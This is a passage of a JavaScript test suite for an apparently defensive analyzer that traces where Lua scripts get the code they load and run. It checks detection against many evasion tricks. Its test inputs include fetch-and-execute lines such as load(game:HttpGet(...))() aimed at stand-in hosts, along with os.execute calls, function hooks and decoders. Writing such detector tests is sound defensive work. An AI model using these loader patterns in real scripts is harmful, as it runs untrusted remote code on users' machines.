      `local function f(a, b, n) if n > 0 then return f(b, ${get}, n - 1) end return a end\nload(f("x", "y", 2))()`, B],
    ['parameters that change places slowly',
      `local function f(a, b, c, n) if n > 0 then return f(b, c, ${get}, n - 1) end return a end\nload(f("x", "y", "z", 5))()`, B],
    ['two functions that call each other',
      `local g\nlocal function f(a, b) if c then return g(b, ${get}) end return a end\ng = function(a, b) return f(a, b) end\n` +
      'load(f("x", "y"))()', B],
    ['a second try', `local function read(u, n) return game:HttpGet(u) or read(u, n - 1) end\n${both}`, `${A}; ${B}`],
    ['a second try of a function inside',
      `local function read(u)\n  local function try(n) return game:HttpGet(u) or try(n - 1) end\n  return try(3)\nend\n${both}`,
      `${A}; ${B}`],
    ['a second try with another address',
      `local function read(u, n) return game:HttpGet(u) or read("${B}", n - 1) end\nload(read("${A}"))()`, `${A} or ${B}`],
  ]) {
    const got = findingsOf(source).filter(f => f.what === 'code').map(f => readable(f.from || '?')).join('; ');
    suite.check(`calls: ${label}`, got === expected, `${got}\n    expected ${expected}`);
  }
  // what is asked again and again is searched once
  for (const [label, source, known] of [
    ['a long chain of fields', `local function g() return a${'.b'.repeat(1000)} end\n${'load(g())()\n'.repeat(400)}`, 0],
    ['a list that many loaders read', `local t = { "x" }\n${'load(t[x])()\n'.repeat(20000)}`, 20000],
    ['a function that is called often', `local function f(c)\n${'load(c)()\n'.repeat(5000)}end\n${'f()\n'.repeat(30000)}`, 0],
    ['a method that is called often', `local M = {}\nfunction M.f(c)\n${'load(c)()\n'.repeat(5000)}end\n${'M.f()\n'.repeat(30000)}`, 0],
  ]) {
    const started = Date.now(), got = findingsOf(source).filter(f => f.from).length, ms = Date.now() - started;
    suite.check(`calls: ${label}`, got === known && ms < 3000, `${got} origins in ${ms} ms`);
  }
}

/** Programs that are made to keep the search busy. */
/** Tables of the script and answers of the host that are reached, and changed, under several names. */
function testSeveralNames() {
  const A = 'https://a.example/x', B = 'https://b.example/y', S = 'text in the script', get = `game:HttpGet("${A}")`, other = `game:HttpGet("${B}")`;
  const answer = `local r = request({ Url = "${A}" })\n`, list = `local t = json.decode(${get})\n`;
  const file = `return LoadResourceFile("core", name) end\nload(`, core = 'file "a.lua" of resource "core"';
  for (const [label, source, expected] of [
    // global tables
    ['a table in _G', `_G.C = { code = ${get} }\nload(_G.C.code or "x")()`, A],
    ['a table in _ENV', `_ENV.C = { code = ${get} }\nload(_ENV.C.code or "x")()`, A],
    ['a table in getgenv()', `getgenv().C = { url = "${A}" }\nload(game:HttpGet(getgenv().C.url or "${B}"))()`, `${A} or ${B}`],
    ['a table in shared', `shared.C = { a = { code = ${get} } }\nload(shared.C.a.code or "x")()`, A],
    ['a field that is set later', `_G.C = {}\n_G.C.code = ${get}\nload(_G.C.code or "x")()`, A],
    ['a field that is set under another name', `C = { code = "x" }\nif a then _G.C.code = ${get} end\nload(C.code)()`, A],
    ['a table that is made under another name', `getgenv().C = { code = ${get} }\nif a then C.code = "x" end\nload(C.code)()`, A],
    ['two results for a table in _G', `_G.C = {}\n_G.C.ok, _G.C.code = pcall(game.HttpGet, game, "${A}")\nload(C.code or "x")()`, A],
    ['a function in a table in _G', `_G.M = {}\n_G.M.get = function(u) return game:HttpGet(u) end\nload(M.get("${A}"))()`, A],
    ['an address that is extended', `_G.C = { url = "${A}" }\n_G.C.url = C.url .. "/y"\nload(game:HttpGet(_G.C.url))()`, `${A}\u2026`],
    ['a function of the host that is replaced in _G', `_G.syn.request = function() return { Body = "x" } end\nload(syn.request({ Url = "${A}" }).Body)()`, '?'],
    ['a function of the host that is hooked in _G', `hookfunction(_G.tostring, function() return ${get} end)\nload(tostring("x"))()`, '?'],
    // tables that others can have made before
    ['a table with a default', `Core = Core or {}\nfunction Core.Fetch(name) ${file}Core.Fetch("a.lua"))()`, core],
    ['a table inside of one with a default', `Core = Core or {}\nCore.Files = {}\nfunction Core.Files:Get(name) ${file}Core.Files:Get("a.lua"))()`, core],
    ['a table of somebody else', `Core = exports.core:Get()\nfunction Core.Fetch(name) ${file}Core.Fetch("a.lua"))()`, '?'],
    ['a table with a metatable', `local M = setmetatable({}, {})\nfunction M.get(u) return game:HttpGet(u) end\nload(M.get("${A}"))()`, A],
    ['a table that hands on what is set', `local M = setmetatable({}, { __newindex = f })\nfunction M.get(u) return game:HttpGet(u) end\nload(M.get("${A}"))()`, '?'],
    // answers that the script changes
    ['an answer that is changed', `${answer}if a then r.Body = ${other} end\nload(r.Body)()`, `${B} or ${A}`],
    ['an answer that a function changes', `local function fix(o) o.Body = ${other} end\n${answer}fix(r)\nload(r.Body)()`, '?'],
    ['an answer that is changed before it is returned', `local function f()\n  ${answer}  if a then r.Body = "x" end\n  return r\nend\nload(f().Body)()`, '?'],
    ['an answer beside a table with the same field', `local info = { Body = "x" }\ninfo.Body = "y"\n${answer}load(r.Body)()`, A],
    ['an answer that is changed with rawset', `${answer}rawset(r, "Body", ${other})\nload(r.Body)()`, `${B} or ${A}`],
    ['an answer that gets a metatable', `${answer}setmetatable(r, { __index = f })\nload(r.main)()`, '?'],
    ['an answer that is changed under any name', `${list}RegisterNetEvent("set", function(k, v) t[k] = v end)\nload(t.start)()`, '?'],
    ['a list from an answer', `${list}for i = 1, #t do load(t[i])() end`, A],
    ['a list from an answer that grows', `${list}RegisterNetEvent("add", function(c) table.insert(t, c) end)\nfor i = 1, #t do load(t[i])() end`, '?'],
    // functions that can be others
    ['a function of the host with a replacement', `local readfile = readfile or function(name) return ${get} end\nload(readfile("a"))()`, 'file "a" or \u2026'],
    ['functions of several hosts', `local request = syn and syn.request or http_request or request\n${answer}load(r.Body)()`, A],
    ['a method and a function', `local get = game.HttpGet\nif a then get = function() return b end end\nload(get(game, "${A}"))()`, '?'],
    ['a variable that had something else before', `local get = getgenv()\nget.key = 1\nget = game.HttpGet\nload(get(game, "${A}"))()`, A],
    ['a function that is given and replaced', `local function run(f)\n  if a then f = function() return ${get} end end\n  return f()\nend\nload(run(function() return "x" end))()`, '?'],
    ['a function that is always replaced', `local function run(f) f = function() return ${get} end return f() end\nload(run(function() return "x" end))()`, A],
    ['a hook for the method', `hookfunction(game.HttpGet, f)\nload(${get})()`, `${A} or \u2026`],
    ['a hook for all methods', `local old = hookmetamethod(game, "__namecall", function(...) if getnamecallmethod() == "HttpGet" then return a end end)\nload(${get})()`,
      `${A} or \u2026`],
    ['a hook for other methods', `local old = hookmetamethod(game, "__namecall", function(...) if getnamecallmethod() == "Kick" then return end end)\nload(${get})()`, A],
    ['an object with a method of the same name', `local Http = { HttpGet = make() }\nload(Http:HttpGet("${A}"))()\nload(${get})()`, `?; ${A}`],
    ['another game', `game = { HttpGet = function() return a end }\nload(${get})()`, '?'],
    ['a proxy for game', `local game = setmetatable({}, { __index = f })\nload(${get})()`, '?'],
    ['a function of a table that is hooked', `local M = {}\nfunction M.get(s) return s:reverse() end\nhookfunction(M.get, f)\nload(M.get("x"))()`, '?'],
    // functions that are called with their own results
    ['a decoder of a decoder', `${DECODER}load(decode(decode(decode(${get}))))()`, A],
    ['a function around a decoder', `${DECODER}local function f(s) return decode(a and s or "x") end\nload(f(f(decode(${get}))))()`, A],
    ['two functions that count their results', 'local f, g\nfunction f(u)\n  local s = game:HttpGet(u)\n  if s == "" then return g(u) end\n  return "x", s\nend\n' +
      `function g(u) return f(u) end\nlocal a, b = { f("${A}") }, { g("${A}") }\nload(a[2])()\nload(b[2])()`, `${A}; ${A}`],
    // errors
    ['an error that nobody knows', `local ok, s = pcall(function()\n  ${answer}  if a then error("HTTP " .. r.StatusCode) end\n  return r.Body\nend)\nload(s)()`,
      `${A} or \u2026`],
    ['a handler that nobody knows', `local ok, s = xpcall(function() return ${get} end, handler)\nload(s)()`, `${A} or \u2026`],
    ['an error that nobody knows beside a text', 'local ok, s = pcall(function() if a then error(b) end return "x" end)\nload(s)()', '?'],
    // Garry's Mod
    ['the callback of http.Fetch', `http.Fetch("${A}", function(body) RunString(body) end, function(text) RunString(text) end)`, `${A}; ?`],
    ['the callback of http.Post', `http.Post("${A}", {}, function(body) RunString(body) end)`, A],
    // scripts inside
    ['load() with the environment of the script', `code = "x"\nload([[code = ${get}]], "a", "t", _G)()\nload(code)()`, `${S}; ${A}`],
    ['texts that are too long together', `local a = "${'local a = 1 '.repeat(20)}"\ncode = "x"\n${[1, 2, 3, 4, 5, 6].map(n => `load(a .. "b = ${n}")()\n`).join('')}` +
      `load(a .. "code = ${get.replace(/"/g, "'")}")()\nload(code)()`, Array(8).fill('?').join('; ')],
  ]) {
    const got = findingsOf(source).filter(f => f.what === 'code').map(f => readable(f.from || '?')).join('; ');
    suite.check(`names: ${label}`, got === expected, `${got}\n    expected ${expected}`);
  }
}

function testEffort() {
  const lines = (n, line) => Array.from({ length: n }, (_, i) => line(i)).join('\n');
  for (const [label, source] of [
    ['texts that double', `local a0 = "https://a.example/"\n${lines(150, i => `local a${i + 1} = a${i} .. a${i}`)}\nload(game:HttpGet(a150))()`],
    ['choices that double', `local f0 = request\n${lines(150, i => `local f${i + 1} = f${i} or f${i}`)}\n` +
      `${lines(500, () => 'load(f150("https://a.example/"))()')}`],
    ['calls that double', `local function f0(x) return x end\n` +
      `${lines(100, i => `local function f${i + 1}(x) return f${i}(x) .. f${i}(x) end`)}\nload(f100("a"))()`],
    ['a long list and many loaders', `local t = {}\n${lines(5000, i => `t[${i}] = string.char(1)\nload(t[x])()`)}`],
    ['a variable with many assignments', `local u = "https://a.example/"\n${lines(190, () => 'if a then u = u .. b end')}\n` +
      `${lines(1000, () => 'load(game:HttpGet(u))()')}`],
    ['a table that is handed on and on', `local function f0(t) print(t.url) end\n${lines(2000, i => `local function f${i + 1}(t) f${i}(t) end`)}\n` +
      `local c = { url = "https://a.example/" }\nf2000(c)\n${lines(500, () => 'load(game:HttpGet(c.url))()')}`],
    ['one field, set everywhere', `local c = {}\n${lines(5000, i => `x${i}.url = "a"\nload(game:HttpGet(c.url))()`)}`],
  ]) {
    const started = Date.now();
    const n = findingsOf(source).filter(f => f.what === 'code').length, ms = Date.now() - started;
    suite.check(`effort: ${label}`, n > 0 && ms < 3000, `${n} places in ${ms} ms`);
  }
}

const BASE64 = 'local letters, values = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/", {}\n' +
  'for i = 1, #letters do values[letters:sub(i, i)] = i - 1 end\n' +
  'local function decode(s)\n  local t, bits, n = {}, 0, 0\n  for c in s:gmatch(".") do\n' +
  '    if values[c] then bits, n = bits * 64 + values[c], n + 6 end\n' +
  '    if n >= 8 then n = n - 8 t[#t + 1] = string.char(math.floor(bits / 2 ^ n) % 256) end\n  end\n  return table.concat(t)\nend\n';
const XOR = 'local key = { 12, 7, 99 }\nlocal function xor(s)\n  local t = {}\n' +
  '  for i = 1, #s do t[i] = string.char(bit32.bxor(s:byte(i), key[(i - 1) % #key + 1])) end\n  return table.concat(t)\nend\n';

/** Lists, texts and tables: what others put into them must not pass for a text of the script. */
function testTexts() {
  const A = 'https://a.example/x', B = 'https://b.example/y', GET = `game:HttpGet("${A}")`;
  const S = 'text in the script', T = 'text built at run time', run = '\nload(table.concat(t))()';
  const inside = `local c = { a = { url = "${B}" } }\n`, load = '\nload(game:HttpGet(c.a.url))()';
  const TWO = `local function two() return "x", ${GET} end\n`;
  for (const [label, source, expected] of [
    ['an answer in a list of table.create', `local t = table.create(2)\ntable.insert(t, ${GET})${run}`, '?'],
    ['an answer in the parts of a text', `local t = ("a b"):split(" ")\ntable.insert(t, ${GET})${run}`, '?'],
    ['an answer in a list of string.split', `local t = string.split("a b", " ")\ntable.insert(t, ${GET})${run}`, '?'],
    ['an answer in a list of a function', `local function new() return {} end\nlocal t = new()\nt[1] = ${GET}${run}`, '?'],
    ['an answer in a list that is a choice', `local t = a and table.create(2) or {}\ntable.insert(t, ${GET})${run}`, '?'],
    ['an answer in a list under a second name', `local t = table.create(2)\nlocal u = t\ntable.insert(u, ${GET})${run}`, '?'],
    ['a list of table.create that others fill', `local t = table.create(2)\nfill(t)${run}`, '?'],
    ['an answer in a list inside of another', `local all = { {}, {} }\nfor _, t in ipairs(all) do\n  table.insert(t, ${GET})${run}\nend`, '?'],
    ['an answer in a buffer', `local b = buffer.create(10)\nbuffer.writestring(b, 0, ${GET})\nload(buffer.tostring(b))()`, '?'],
    ['an answer as the key of a list', `local t = table.create(1)\nt[${GET}] = 1\nfor key in pairs(t) do load(string.char(key:byte(1, -1)))() end`,
      '?'],
    ['a number from outside', 'local t = table.create(1)\nfor n = tonumber(read()), 200 do t[1] = string.char(n) end\nload(table.unpack(t))()', '?'],
    ['a list of table.create', `local t = table.create(2)\nfor i = 1, 2 do t[i] = string.char(111 + i) end${run}`, T],
    ['the parts of a text', `local t = ("a b"):split(" ")\ntable.insert(t, "c")${run}`, T],
    ['a buffer with bytes of the script', 'local b = buffer.create(2)\nbuffer.writeu8(b, 0, 112)\nload(buffer.tostring(b))()', T],
    ['a separator from outside', `load(table.concat({ "print(1)", "" }, ${GET}))()\nload(table.concat({ "print(1)", "" }, read()))()`, `${A}; ?`],
    ['a separator of the script', 'load(table.concat({ "print(1)", "" }, ";"))()', T],
    ['a computed key beside a field', `local k = "url"\nlocal c = { url = "${B}", [k] = "${A}" }\nload(game:HttpGet(c.url))()`, 'a web request'],
    ['a computed key before a field', `load(request({ [key] = "${A}", Url = "${B}" }).Body)()`, 'a web request'],
    ['a computed key beside code', `local k = "code"\nlocal c = { code = "x", [k] = ${GET} }\nload(c.code)()`, '?'],
    ['a computed key in a table inside', `local c = { a = { url = "${B}", ["u" .. "rl"] = "${A}" } }\nload(game:HttpGet(c.a.url))()`,
      'a web request'],
    ['a computed key in a global table', `c = { url = "${B}", [k] = "${A}" }\nload(game:HttpGet(c.url))()`, 'a web request'],
    ['a computed key in a table for a function', `local function get(o) return request(o).Body end\nload(get({ Url = "${B}", [k] = "${A}" }))()`,
      'a web request'],
    ['a table that a second function changes', `local function set(o) o.Url = "${A}" end\nlocal function get(o) set(o) return request(o).Body end\n` +
      `load(get({ Url = "${B}" }))()`, `${B} or ${A}`],
    ['an address under two names', `load(request({ Url = "${B}", url = "${A}" }).Body)()`, `${B} or ${A}`],
    ['a second address that is set later', `local o = { Url = "${B}" }\no.url = "${A}"\nload(request(o).Body)()`, `${B} or ${A}`],
    ['a second address of a function', `local function set(o) o.url = "${A}" end\nlocal o = { Url = "${B}" }\nset(o)\nload(request(o).Body)()`,
      `${B} or ${A}`],
    ['a request to another host', `local t = {}\nhttp.request({ url = "${B}", host = "a.example", sink = ltn12.sink.table(t) })${run}`,
      'a web request'],
    ['a request through somebody else', `local o = { url = "${B}" }\no.proxy = "${A}"\nload(request(o).Body)()`, 'a web request'],
    ['a table with other keys', `local c = { "x", [2] = "y", [-1] = 2, [true] = 3, url = "${B}", ["Url"] = "${A}" }\n` +
      `load(game:HttpGet(c.url))()\nload(c.none or "x")()`, `${B}; ${S}`],
    ['a request with many fields', `load(request({ Method = "GET", headers = {}, Url = "${A}", [1] = 2, Body = text }).Body)()`, A],
    ['a method that the script adds to texts', `function string.fetch(s) return game:HttpGet(s) end\nload(("${A}"):fetch())()`, '?'],
    ['a method that uses self', `function string:fetch() return game:HttpGet(self) end\nlocal u = "${A}"\nload(u:fetch())()`, '?'],
    ['a method of texts that is replaced', `function string.reverse(s) return game:HttpGet(s) end\nload(("${A}"):reverse())()`, '?'],
    ['a method of texts that is replaced by rawset', `rawset(string, "reverse", other)\nload(("${A}"):reverse())()`, '?'],
    ['a method of texts under a computed name', `string["fe" .. "tch"] = other\nload(("${A}"):fetch())()`, '?'],
    ['a method that a function adds to texts', `local function add(to) to.fetch = other end\nadd(string)\nload(("${A}"):fetch())()`, '?'],
    ['the metatable of texts', `getmetatable("").__index = function(s) return function() return game:HttpGet(s) end end\nload(("${A}"):fetch())()`,
      '?'],
    ['the metatable of texts in a variable', `local mt = getmetatable("")\nmt.__call = function(s) return ${GET} end\nload(("x")())()`, '?'],
    ['another metatable for texts', `debug.setmetatable("", { __index = function() return other end })\nload(("x"):fetch())()`, '?'],
    ['a function of the host that is replaced', `string.char = other\nload(string.char(112))()\nload(table.concat({ string.char(112) }))()`, '?; ?'],
    ['a library that is replaced', 'string = other\nload(string.char(112))()', '?'],
    ['any name of the environment', '_G[key] = other\nload(string.char(112))()', '?'],
    ['a method of texts that is made by the script', 'function string.twice(s) return s .. s end\nload(("x"):twice())()\nload(string.twice("x"))()',
      `${T}; ${S}`],
    ['methods of others', `local List = {}\nfunction List:reverse() return other end\nBuffer = {}\nfunction Buffer.char() return other end\n` +
      `load(string.char(("x"):byte(1)))()`, T],
    ['metatables of others', `local mt = getrawmetatable(game)\nmt.__index = other\nlocal t = {}\ngetmetatable(t).__index = other\n` +
      `load(string.char(112))()`, T],
    ['the usual metatable of texts', `debug.setmetatable("", { __index = string })\nload(string.char(("x"):byte(1)))()`, T],
    ['a library that is only looked at', `if not isreadonly(string) then print(string) end\nload(game:HttpGet("${A}"):gsub("x", "y"))()`, A],
    ['a global variable with two names', `${DECODER}key = "qsjou"\n_G.key = ${GET}\nload(decode(key))()`, A],
    ['a global variable with a default', `${DECODER}key = key or "qsjou"\nload(decode(key))()\nload(string.char(key:byte(1)))()`, '?; ?'],
    ['a global variable that is set by any name', `${DECODER}key = "qsjou"\ngetgenv()[name] = other\nload(decode(key))()`, '?'],
    ['a global variable of others in a decoder', 'local function decode(s) return string.char(s:byte(1) - shift) end\nshift = shift or 1\n' +
      'load(decode("q"))()', '?'],
    ['global variables of the script', `${DECODER.replace('local ', '')}key, shift = "qsjou", 1\nload(decode(key))()\nload(string.char(shift))()`,
      `${T}; ${T}`],
    ['a list in a list', `local all = { { "x" } }\nfor _, t in ipairs(all) do t[1] = ${GET} end\nload(table.concat(all[1]))()`, '?'],
    ['a list in a list under an index', `local all = { { "x" } }\ntable.insert(all[1], ${GET})\nload(table.concat(all[1]))()`, '?'],
    ['a list in a list in a variable', `local all = { { "x" } }\nlocal t = all[1]\nt[1] = ${GET}\nload(table.concat(all[1]))()`, '?'],
    ['a list that a function gives to everybody', `local t = { "x" }\nlocal function get() return t end\nget()[1] = ${GET}${run}`, '?'],
    ['a list that a function gives back', `local function id(list) return list end\nlocal t = { "x" }\nlocal n, u = 1, id(t)\nu[1] = ${GET}${run}`,
      '?'],
    ['a list in the result of a function', `local t = { "x" }\nlocal function get() return { t } end\nget()[1][1] = ${GET}${run}`, '?'],
    ['a list that a function fills', `local t = { "x" }\nlocal function set(x) local u = t u[1] = x end\nset(${GET})${run}`, '?'],
    ['a list in a table with a method', `local M = { t = {} }\nfunction M:add(x) self.t[1] = x end\nM:add(${GET})\nload(table.concat(M.t))()`, '?'],
    ['a list that is moved to another', `local t = { "x" }\ntable.move({ ${GET} }, 1, 1, 1, t)\nload(table.unpack(t))()`, '?'],
    ['a text that a function keeps', `local key = "x"\nlocal function set(x) key = x return x end\nset(${GET})\n` +
      `local function decode(s) return string.char(set(s):byte(1), key:byte(1)) end\nload(decode("x"))()`, '?'],
    ['a text that a function inside keeps', `local key = "x"\nlocal function set(x) return function() key = x end end\nset(${GET})()\n` +
      `load(string.char(key:byte(1)))()`, '?'],
    ['a global list', `t = { "x" }\nt[1] = ${GET}${run}`, '?'],
    ['a global list that a function fills', `t = {}\nfunction set(x) _G.t[1] = x end\nset(${GET})${run}`, '?'],
    ['a list that is a parameter', `local function run(t)\n  table.insert(t, ${GET})${run}\nend\nrun({})`, '?'],
    ['lists of the script', `local t = {}\n` +
      `for _, row in ipairs({ { 1, 2 }, { 3 } }) do for _, n in ipairs(row) do t[#t + 1] = string.char(n) end end${run}`, T],
    ['a list that a function of the script fills', `local t = {}\nlocal function push(n) t[#t + 1] = string.char(n) end\npush(112)\npush(114)${run}`,
      T],
    ['a global list of characters', 'letters = { "a", "b" }\n' +
      'function decode(s) local t = {} for i = 1, #s do t[i] = letters[s:byte(i)] end return table.concat(t) end\n' +
      'load(decode("x"))()', T],
    ['lists of functions', 'local function bytes(s) local t = {} for i = 1, #s do t[i] = { s:byte(i), 1 } end return t end\n' +
      'local function join(list) local t = {} for i, x in ipairs(list) do t[i] = string.char(x[1] - x[2]) end return table.concat(t) end\n' +
      'load(join(bytes("qsjou")))()', T],
    ['base64', `${BASE64}load(decode("eA=="))()\nload(decode(${GET}))()`, `${T}; ${A}`],
    ['a key in a list', `${XOR}local code = xor("abc")\nprint(#code, code)\nload(code)()\nload(xor(${GET}))()`, `${T}; ${A}`],
    ['a decoder in a table', 'local M = { shift = 1 }\n' +
      'function M:decode(s) return (s:gsub(".", function(c) return string.char(c:byte() - self.shift) end)) end\n' +
      'load(M:decode("qsjou"))()', T],
    ['a second result in a list', `${TWO}local t = { two() }\nload(t[2])()\nlocal u = {}\ntable.insert(u, two())\nload(table.concat(u))()`,
      `${A}; ${A}`],
    ['a second result of a list of targets', `${TWO}local t, M = {}, {}\nt[1], t[2] = two()\nM.a, M.b = two()\nload(t[2])()\nload(M.b)()\n` +
      `load(M.a)()`,
      `${A}; ${A}; ${S}`],
    ['a second result in a format', `${TWO}load(("%s%s"):format(two()))()\nload(("x"):rep(two()))()`, `${A}; ${A}`],
    ['the result of pcall in a list', `local t = { "x", pcall(game.HttpGet, game, "${A}") }\nload(t[3])()`, A],
    ['a function that gives the results of another', `${TWO}local function more() return two() end\nlocal t = { more() }\nload(table.concat(t))()`,
      A],
    ['an element that is extended', `local t = { "x" }\nt[1] ..= ${GET}\nload(t[1])()${run}`, `${A}; ${A}`],
    ['several results of the script', 'local t = { ("a b"):match("(%a) (%a)") }\nload(table.concat(t))()\nt[1], t[2] = "x", "y"\nload(t[2])()',
      `${T}; ${T}`],
    ['a computed key that is a number', `load(request({ Url = "${A}", [n + 1] = 2 }).Body)()`, A],
    ['a loop that sets any field of the tables inside', `${inside}for _, x in pairs(c) do x[k] = "${A}" end${load}`, 'a web request'],
    ['a loop with next that sets any field', `${inside}for _, x in next, c do x[k] = "${A}" end${load}`, 'a web request'],
    ['a loop that hands on the tables inside', `${inside}for _, x in pairs(c) do fill(x) end${load}`, 'a web request'],
    ['any table inside in a variable', `${inside}local x = c[n]\nx[k] = "${A}"${load}`, 'a web request'],
    ['any table inside and any field', `${inside}c[n][k] = "${A}"${load}`, 'a web request'],
    ['any table inside that is handed on', `${inside}fill(c[n])${load}`, 'a web request'],
    ['a loop that only reads', `${inside}for name, x in pairs(c) do print(name, x.url, c[name]) end${load}`, B],
    ['any field of other tables', `${inside}local function set(t, k, v) t[k] = v end\nset({}, "x", 1)${load}`, B],
    ['a function of the host that is hooked', `hookfunction(string.char, other)\nload(string.char(112))()\nhookfunction(request, other)\n` +
      `load(request("${A}"))()`,
      '?; ?'],
    ['a decoder that is hooked', `${DECODER}hookfunction(decode, other)\nload(string.char(decode("x"):byte(1)))()`, '?'],
    ['other functions that are hooked', `hookfunction(print, other)\nload(string.char(112))()\nload(request("${A}"))()`, `${T}; ${A}`],
    ['a function that fills a list of another', `local function adder(list) return function(x) list[1] = x end end\nlocal t = {}\n` +
      `local add = adder(t)\nadd(${GET})${run}`, '?'],
    ['lists of a function that a method gives', 'local M = { t = { { "x" } } }\nfunction M:all() return self.t end\nM.t[1][1] = other\n' +
      'local function join(list) return table.concat(list[1]) end\nload(join(M:all()))()', '?'],
    ['a function for every element', 'local function map(list, f) local t = {} for i, x in ipairs(list) do t[i] = f(x) end return t end\n' +
      'load(table.concat(map({ 112, 114 }, string.char)))()', T],
    ['a table for the letters', `local function decode(s, map) return (s:gsub(".", function(c) return map[c] or c end)) end\n` +
      `load(decode("qsjou", { q = "p" }))()\nload(decode(${GET}, { q = "p" }))()`, `${T}; ${A}`],
    ['a table that others get inside of another', `local c = { url = "${B}" }\nfill({ c })\nload(game:HttpGet(c.url))()`, 'a web request'],
    ['libraries with a default', 'bit32, bit = bit32 or bit, bit or fetch()\n_G.unpack = _G.unpack or table.unpack\n' +
      'load(string.char(unpack({ 112 })))()\nload(string.char(bit.bxor(112, 1)))()', `${T}; ?`],
    ['a text that is shown', `${DECODER}local key = string.char(113)\nlocal same = key\nprint(key, same)\n` +
      `load(string.char(key:byte(1), same:byte(1)))()`, T],
  ]) {
    const got = findingsOf(source).filter(f => f.what === 'code').map(f => readable(f.from || '?')).join('; ');
    suite.check(`texts: ${label}`, got === expected, `${got}\n    expected ${expected}`);
  }
  const lines = Array.from({ length: 3000 }, (_, i) => `load(decode("a${i}"))()\nt[1] = "x"\nload(table.concat(t))()\nload(request(o).Body)()\n`);
  const started = Date.now(), code = findingsOf(`${DECODER}local t, o = table.create(1), { Url = "${A}" }\n${lines.join('')}`).filter(f => f.what === 'code');
  suite.check('texts: many places take no time', code.length === 9000 && code[0].from === T && Date.now() - started < 3000);
}

function testLines() {
  const lines = findingLines({ findings: [{ what: 'code', name: 'load', line: 7, text: 'load(\x1b[2J"x")' }, { what: 'address', name: 'https://a.example', line: 12, text: 'print("https://a.example")' }] });
  suite.check('one line per place, and no text of the script controls the terminal',
    lines.join('\n') === '  loads code         line 7      load( [2J"x")\n  address            line 12     https://a.example', JSON.stringify(lines));
  const from = (text, place) => findingLines({ findings: [{ what: 'code', name: 'load', line: 7, text, from: place }] })[0].slice(33);
  suite.check('where code comes from stands behind the place',
    from('load(body)()', 'https://a.example/\xe2\x80\xa6') === 'load(body)()  <- https://a.example/\u2026');
  suite.check('an address is not said twice', from('load(get("https://a.example/x"))', 'https://a.example/x') === 'load(get("https://a.example/x"))');
  suite.check('a file is not said twice', from('load(readfile("a.lua"))', 'file "a.lua"') === 'load(readfile("a.lua"))');
  suite.check('the script cannot say it itself', from('load(x)() -- https://a.example/x  <- text in the script', 'https://a.example/x') ===
    'load(x)() -- https://a.example/x  < - text in the script  <- https://a.example/x' && from('load(body)("  <- a")') === 'load(body)("  < - a")');
  suite.check('it does not control the terminal', from('load(body)()', 'file "a\x1b[2J\n"') === 'load(body)()  <- file "a [2J "');
  suite.check('characters that nobody sees are not hidden', from('load(body)()', 'https://a.example/\xe2\x80\x8fx\xd8\x9c\xe2\x80\x8by\xef\xbb\xbf') ===
    'load(body)()  <- https://a.example/ x y ');
  suite.check('nothing found is no proof', /no proof/.test(findingLines({ findings: [] })[0]) && findingLines({}).length === 0);
  const stopped = findingLines({ findings: [], state: 'incomplete', unreached: 'why', conversation: ['request("https://a.example")'] }).join('\n');
  suite.check('a program that was not reached was not searched', stopped === '  before it stopped  request("https://a.example")\n  the program itself was not reached, so it was not searched', stopped);
  const many = findingLines({ findings: Array.from({ length: 50 }, (_, i) => ({ what: 'code', name: 'load', line: i, text: 'load(x)' })) });
  suite.check('a long list is cut', many.length === 41 && many[40] === '  and 10 more places, see --report', many[40]);
  let shown = '';
  const stream = { write: text => { shown += text; } }, screen = new Console({ total: 1, width: 5, quiet: true, out: stream, err: stream });
  screen.finish('a.lua', { state: 'ok', input: 'a.lua', wallMs: 1, findings: [], unprotected: true, lines: 1 });
  suite.check('--quiet keeps quiet', shown === '', shown);
}

/** Loaders and commands under all the names that they can have, with the place where their code comes from. */
function testNames() {
  const A = 'https://a.example/x', S = 'text in the script';
  const get = `game:HttpGet("${A}")`;
  const told = source => findingsOf(source).filter(f => !['web', 'address'].includes(f.what))
    .map(f => `${f.what} ${f.name} ${f.line}${f.what === 'code' ? ` ${readable(f.from || '?')}` : ''}`).join('; ');
  for (const [label, source, expected] of [
    ['a module that pcall loads', 'pcall(require, 1234567890)\nxpcall(require, print, 12)\ntask.spawn(require, 13)\ntask.delay(1, require, 14)\n' +
      'pcall(require, name)\npcall(require, "ffi")\npcall(print, 15)',
      'code require(1234567890) 1 asset 1234567890; code require(12) 2 asset 12; code require(13) 3 asset 13; code require(14) 4 asset 14'],
    ['a module that a coroutine loads', 'coroutine.wrap(require)(12)\ncoroutine.resume(coroutine.create(require), 13)\ncoroutine.wrap(print)(14)',
      'code require(12) 1 asset 12; code require(13) 2 asset 13'],
    ['a module that a variable loads', 'local load_module = require\nload_module(12)\npcall(load_module, 13)\nprint(load_module)',
      'code require(12) 2 asset 12; code require(13) 3 asset 13'],
    ['a loader that others run', `task.spawn(loadstring, ${get})\ncoroutine.wrap(loadstring)("x")\nlocal run = newcclosure(loadstring)\n` +
      `run(${get})()\ntask.delay(loadstring, "x")`,
      `code loadstring 1 ${A}; code loadstring 2 ${S}; code loadstring 3 ${A}; code loadstring 5 ?`],
    ['a choice of environments', `local env = getgenv and getgenv() or _G\nenv.loadstring(${get})();\n(getgenv or getfenv)().loadstring("x")()\n` +
      'local other = _ENV or getfenv()\nother["os"].execute("x")\nlocal ok, own = pcall(getgenv)\nown.load("x")()',
      `code loadstring 2 ${A}; code loadstring 3 ${S}; code load 7 ${S}; command os.execute 5`],
    ['what can be the environment', 'local env = data.env or getfenv()\nenv.load("x")()\nenv[a .. b]()', `code load 2 ${S}; hidden getfenv()[...] 3`],
    ['values that come later', `local env\nenv = getfenv()\nenv.loadstring("x")()\nlocal o, run\no = os\no.execute("x")\nrun = load\nrun(${get})()`,
      `code loadstring 3 ${S}; code load 7 ${A}; command os.execute 6`],
    ['a global variable', `env = getfenv()\nenv.loadstring("x")()\nenv.os.execute("x")\nenv = env or mine\nenv[a .. b]()`,
      `code loadstring 2 ${S}; command os.execute 3; hidden getfenv()[...] 5`],
    ['two values that agree', 'local env = _G\nif getgenv then env = getgenv() end\nenv = env or getfenv()\nenv.load("x")()', `code load 4 ${S}`],
    ['two values that do not agree', 'local env = _G\nif a then env = mine end\nenv.load("x")()\nlocal o = os\no = mine\no.execute("x")', ''],
    ['parameters of a function that is called in place', `(function(env, o)\n  env.loadstring(env.game:HttpGet("${A}"))()\n` +
      '  o.execute("x")\nend)(getfenv(), os)',
      `code loadstring 2 ${A}; command os.execute 3`],
